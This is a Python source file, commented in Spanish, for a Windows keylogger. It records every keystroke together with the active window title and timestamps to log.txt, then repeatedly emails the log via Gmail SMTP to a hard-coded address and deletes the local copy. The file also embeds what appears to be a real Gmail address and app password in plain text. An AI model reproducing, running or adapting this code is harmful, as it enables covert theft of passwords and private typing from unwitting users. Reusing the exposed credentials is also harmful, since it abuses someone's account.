import os
#import sys
#import datetime
import time
import pynput
from pynput.keyboard import Key, Listener
import smtplib
#import keyboard
import win32gui

import smtplib, ssl
#import getpass

from email import encoders
from email.mime.base import MIMEBase
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart

def email():
    username = "antoniomtz2001torres10ocram@gmail.com" #<- Escribe tu E-mail
    password = "zfyd zdfg shbz ljuo" #<- Escribe tu contraseña de aplicación
    
    destinatario = "antoniomtz2001torres10ocram@gmail.com" #<- Escribe tu E-mail
    asunto="Reporte Keylogger"
    
    #Formato del mensaje
    mensaje = MIMEMultipart("alternative")
    mensaje["Subject"] = asunto
    mensaje["From"] = username
    mensaje["To"] = destinatario
    #Formato en HTML
    html = f"""
    <html>
    <body>
        Reporte de entradas tecleadas
    </body>
    </html>
    """
    
    parte_html = MIMEText(html, "html")
    #Adjunta archivo de texto
    mensaje.attach(parte_html)
    archivo = "log.txt"
    with open(archivo, "rb") as adjunto:
        contenido_adjunto = MIMEBase("application", "octet-stream")
        contenido_adjunto.set_payload(adjunto.read())
        encoders.encode_base64(contenido_adjunto)
        contenido_adjunto.add_header(
            "Content-Disposition",
            f"attachment; filename= {archivo}",
            )
        mensaje.attach(contenido_adjunto)
        mensaje_final = mensaje.as_string()
        #Crear la conexion con servidor Gmail
        context = ssl.create_default_context()
        #Accede a mail y envía
        with smtplib.SMTP_SSL("smtp.gmail.com", 465, context = context) as server:
            server.login(username,password)
            print("Inició sesión!")
            server.sendmail(username, destinatario, mensaje_final)
            print("Mensaje enviado")

count = 0
keys = []
active = 0
arr = []
def on_press(key):
    global keys,count,active,arr
    #Si presiona ENTER
    if key == Key.enter:
        #Maneja mayusculas
        for i in range(len(keys)):
            if active %2 != 0:
                keys[i] = str(keys[i]).upper()

            if keys[i] == "+":
                active += 1

        #Elimina CAPS-LOCK
        for i in range(len(keys)):
            if keys[i] == "+":
                pass
            else:
                arr.append(keys[i])
        #Actualiza lista
        keys = arr
        #Agrega salto de línea
        keys.append("\n")
        #Escribe en archivo y reinicia listas
        write_file(keys)
        keys = []
        arr = []
        #Sí se han presionado cierto número de ENTERs
        count += 1
        if count > 5:
            email()
            if os.path.exists("log.txt"):
                os.remove("log.txt")
            count = 0

    #Maneja teclas de control
    elif key == '"':
        keys.append('"')
    elif key == Key.shift_r:
        keys.append("")
    elif key == Key.ctrl_l:
        keys.append("")
    elif key == Key.space:
        keys.append(" ")
    #Borrar caracter
    elif key == Key.backspace:
        if len(keys)==0:
            pass
        else:
            keys.pop(-1)
    elif key == Key.caps_lock:
        keys.append("+")
    #Agrega cualquier otra técla (Alfanuméricos)
    else:
        keys.append(key)
    print("{0}".format(key))

#Escribe en el archivo la ventana, la fecha y la hora
def write_file(keys):
    with open("log.txt", "a") as f:
        active_window = win32gui.GetWindowText (win32gui.GetForegroundWindow())
        f.write(f"Ventana: {active_window}   ")
        f.write(time.strftime("%d/%m/%y   "))
        f.write(time.strftime("%I:%M:%S   "))
        for key in keys:
            k=str(key).replace("'","")

            if k.find("\n")>0:
                f.write(k)
            
            # elif key.find('"a')>0:
            #     f.write()
                
            elif k.find('Key')== -1:
                f.write(k)
            
#Secuencia de control, si presiona ESCAPE finaliza el programa 
def on_release(key):
    
    if key == Key.esc:
        return False
 
def main():
    #Reinicia el archivo al inicio de la ejecución
    if os.path.exists("log.txt"):
        os.remove("log.txt")
    else:  
        pass
    #Ejecuta escucha del teclado
    with Listener(on_press = on_press, on_release = on_release) as listener:
        listener.join()
    
if __name__ == '__main__':
    main()